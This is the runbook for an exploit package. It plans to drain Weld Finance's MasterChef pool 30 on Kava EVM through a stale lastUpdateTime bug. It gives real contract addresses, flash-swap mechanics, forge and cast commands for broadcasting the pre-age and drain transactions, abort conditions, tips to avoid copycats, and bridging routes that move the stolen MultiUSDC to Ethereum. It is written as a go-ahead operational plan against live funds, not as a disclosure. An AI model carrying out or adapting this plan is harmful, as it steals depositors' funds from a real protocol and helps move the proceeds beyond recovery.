# EX-298 — Weld Finance stale `lastUpdateTime` drain — Kava EVM (chain ID 2222)

**Verdict:** GO (maturity_gated) · **Maturity:** 31 days after `preAge()` · **Pinned fork block:** 24,177,607

This package has two phases:
1. **T0 — Pre-age** (`preAge()`): deploy the helper child and call `deposit(30, 0)` from both
   the main contract and the child. No principal is locked; only gas is spent. This sets
   `nextHarvestUntil = t0 + 2,678,400` (31 days) and stale `lastUpdateTime = t0`.
2. **T0 + 31 days — Drain + exit + bridge** (`executeAtMaturity()`, `exitToAxlUSDC()`,
   `bridgeToEthereum()`): two sequential flash swaps from the Equilibre MAI/MultiUSDC pair
   `0xB65D7381686A7829dC238AbF785BB2dEE313fB20` (callback `hook()`, fee 4 bps) deposit/withdraw
   pre-aged accounts against MasterChef pool 30, draining the pool from 391,915,353 to 1
   micro-unit. Profit (MultiUSDC, which is **depegged Multichain-bridged USDC**, not $1 USDC)
   is swapped to axlUSDC via Equilibre, then bridged to Ethereum through SquidRouter/Axelar.

## Addresses

| Item | Address |
|---|---|
| Weld MasterChef | `0xAbF3edbDf79dAfBBd9AaDBe2efEC078E557762D7` |
| Pool 30 staked token (MultiUSDC, 6 dec) | `0xfA9343C3897324496A05fC75abeD6bAC29f8A40f` |
| Flash-liquidity pair (MAI/MultiUSDC) | `0xB65D7381686A7829dC238AbF785BB2dEE313fB20` |
| Equilibre axlUSDC/MultiUSDC exit pair | `0x7a08708E06A118F2B22C9000A990155bdEdC31d1` |
| axlUSDC | `0xEB466342C4d449BC9f53A865D5Cb90586f405215` |
| SquidRouter (Kava & Ethereum) | `0xce16F69375520ab01377ce7B88f5BA8C48F8D666` |
| Official USDt (for KAVA gas swap) | `0x919C1c267BC06a7039e03fcc2eF738525769109c` |
| SquidRouter on Ethereum (destination contract) | `0xce16F69375520ab01377ce7B88f5BA8C48F8D666` |

Live exit facts at pin: MultiUSDC market price ~$0.0185 (Gecko/DefiLlama); 341.345628
MultiUSDC → **6.702106 axlUSDC** at the pinned quote; exit bridge fee 4 KAVA (~$0.107);
net profit at 31 days ≈ **$6.54** (all-in after funding/bridge/gas). The MasterChef balance
was 391,915,353 units at pin and 391,915,353 at latest check; pair had 71,616.612243 USDC
units of flash liquidity.

## Environment variables (never write values into files)

```bash
export RPC_URL="<Kava EVM RPC>"                  # e.g. https://evm.kava-rpc.com
export KAVA_RPC_URL="$RPC_URL"                   # used by fork test
export PRIVATE_KEY="<funded Kava deployer key>"  # env only
export CONFIRM_BROADCAST="NO"                    # keep NO until ready
# Phase 2:
export DRAINER_ADDRESS="<WeldDrainer address from phase 1>"
export RECIPIENT="<Ethereum address to receive USDC>"
export BRIDGE_FEE_WEI="4000000000000000000"      # 4 KAVA sent to Axelar gas service
export STEP="all"                                # all | execute | exit | bridge
```

## Phase 1 — Dry run (default) and pre-age

Dry run (no signing/broadcast):
```bash
bash run.sh --dry-run
```
Runs `forge test --match-path test/WeldDrainer.t.sol` at fork block 24,177,607 and executes
the full simulated lifecycle including the 31-day warp, integrated exit swap and SquidRouter
bridge call. Expected: `PASS`, `usdc_after_drain: 341345628`, `chef_after_drain: 1`,
`axl_quote: 6702106`, `axl_after_exit: 6702106`, `bridge_ok: 1`.

Broadcast pre-age at T0 (requires explicit confirmation):
```bash
export CONFIRM_BROADCAST="YES"
bash submit.sh preage
```
`forge script` deploys `WeldDrainer` then calls `preAge()` from the owner EOA. Record the
deployed address from `broadcast/PreAge.s.sol/2222/run-latest.json` (or `-vv` output) and
set `DRAINER_ADDRESS`. Fund the EOA with ~0.01 KAVA for gas (gas at pin is 1 gwei; total
lifecycle gas <3M gas ≈ $0.0001). The bridge/funding route from an ETH treasury is:
Ethereum USDC → SquidRouter `bridgeCall` (`bridgedTokenSymbol="USDC"`, `destinationChain="kava"`,
dest contract `0xce16F...`, payload `abi.encode(recipient, bytes32(0))`) → axlUSDC on Kava; then
swap part of axlUSDC → official USDt (`0x4a18...`, 0.15 axlUSDC → 0.135763 USDt) → WKAVA
(`0xbe87...`, 5.037438 KAVA) and unwrap to native KAVA. A 0.5 USDC bridge with ~$0.04 total
Gas/fee is sufficient; simulated funding route is in `../evidence/squid_funding_test.log`.

## Phase 2 — At or after T0 + 31 days

Check maturity with `cast call $DRAINER_ADDRESS "preAged()(bool)" --rpc-url $RPC_URL` and
`cast call $CHEF "userInfo(uint256,address)(uint256,uint256,uint256,uint256,uint256)" 30 $DRAINER_ADDRESS --rpc-url $RPC_URL`
(timestamp must be ≥ `nextHarvestUntil`). Then:
```bash
export CONFIRM_BROADCAST="YES"
export DRAINER_ADDRESS="<address>"
export RECIPIENT="<Ethereum recipient>"
bash submit.sh execute
```
This sends up to three owner transactions: `executeAtMaturity()`, `exitToAxlUSDC()`,
`bridgeToEthereum{value: 4000000000000000000}(RECIPIENT, 4e18)`. Use `STEP=execute|exit|bridge`
to retry an individual step if one reverts. `bridgeToEthereum` requires the caller to hold
4 KAVA (plus gas) unless the contract is pre-funded. The bridge payload length is 64 bytes
so SquidRouter on Ethereum sends the bridged USDC directly to `RECIPIENT`.

## Preflight / abort conditions

Abort or re-plan if:
- `MasterChef.balanceOf(pool30 staked token)` is not ~391,915,353 micro-units (pool already
  drained, refilled, or owner changed state).
- `preAge()` was not executed at least 2,678,400 seconds ago (`block.timestamp < nextHarvestUntil`).
- Pair `0xB65D...` MultiUSDC liquidity < 63,212,153,548 units (101,500 expected for two loops;
  live pin had 71,616,612,243).
- `exitToAxlUSDC` quote returns 0 / pool axlUSDC reserve insufficient; or SquidRouter `paused() == true`.
- KAVA/USDC/Axelar quote changes such that expected net < $5 (current net ≈ $6.54 at 4 KAVA fee).
- `preAge()` is called from a wallet that does not control `WeldDrainer` owner; onlyOwner
  guards all functions.

## Private mempool / ordering

Kava EVM has **no private mempool / Flashbots relay**; transactions go through the public
Kava RPC/Tendermint mempool. Mitigation: the drain transaction is atomic (both flash loops +
repayment in one tx; no profit left on-chain in the MasterChef), submit directly to the
Kava public RPC (`https://evm.kava-rpc.com`) with a tight fee, and avoid advertising the
pre-aged accounts. Copycat risk: another actor with pre-aged accounts could race the
maturity block and drain the pool first; the pool is shared public state. If front-run,
the atomic tx reverts and only Kava gas (~$0.00004) is lost.

## Rollback / exit plan

No funds are locked in phase 1 beyond the dust/tiny gas. If phase 2 `executeAtMaturity`
reverts, no MasterChef state changes persist; retry when conditions pass. If drain succeeds
but `exitToAxlUSDC` or `bridgeToEthereum` fails, the drained MultiUSDC/axlUSDC remains in
`WeldDrainer` and can be recovered with `STEP=exit` then `STEP=bridge` (owner only). If the
Axelar/Squid bridge is unavailable, swap the axlUSDC to official USDt via `0x4a18...`
(6.702106 axlUSDC → 5.7845 USDt at pin, then Stargate V2 Kava USDT pool
`0x41A5b0470D96656Fb3e8f68A218b39AdBca3420b` or sell KAVA via a CEX fallback.
